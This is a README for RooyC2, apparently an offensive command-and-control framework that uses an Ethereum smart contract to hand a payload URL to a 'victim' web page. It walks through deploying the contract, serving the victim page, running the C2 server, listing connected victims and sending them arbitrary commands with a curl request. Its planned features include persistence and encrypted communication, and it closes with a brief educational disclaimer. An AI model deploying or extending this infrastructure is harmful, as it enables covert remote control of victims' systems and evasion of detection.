# RooyC2

A command and control (C2) system using smart contracts for coordination.

## Overview

This project consists of:
- **Smart Contract**: Ethereum-based C2 coordination point
- **Web Interface**: Victim WebPage (`web/`)
- **C2 Server**: Command handling backend (`server.py`)

## Prerequisites

- Local Ethereum node (e.g., Anvil)
- Foundry
- Python 

## Deployment

### 1. Deploy Contract
```bash
forge create src/RooyC2.sol:RooyC2 \
    --private-key <your_private_key> \
    --broadcast \
    --constructor-args "http://127.0.0.1:8000" \
    --rpc-url localhost
```

### 2. Update Web Interface
1. Copy the deployed contract address to `CONTRACT_ADDRESS` in `web/index.html`
2. Generate the function selector:

```bash
cast sig "payloadURL()"
```

3. Update `SELECTOR` in `web/index.html` with the generated value

## Operation

### Start Victime WebPage

```bash
cd web
python -m http.server 3000
```

Access at: `http://localhost:3000`

### Start C2 Server

```bash
python server.py
```

## Testing

1. Check for victim connections:

```
GET http://localhost:8000/victims?token=YOUR_TOKEN
```

2. Send commands to victims:

```bash
curl -X POST http://localhost:8000/command?token=YOUR_TOKEN \
    -H "Content-Type: application/json" \
    -d '{
      "victim_id": "VICTIM_ID",
      "command": "your_command_here"
    }'
```


## Future Improvements

- [ ] Multi-chain contract deployments
- [ ] Enhanced authentication
- [ ] Encrypted communication
- [ ] Load balancing for C2 servers
- [ ] Client persistence mechanisms
- [ ] Logging and audit system
- [ ] Admin role management

## Disclaimer

For educational and authorized testing purposes only. Ensure you have proper authorization before deploying in any environment.

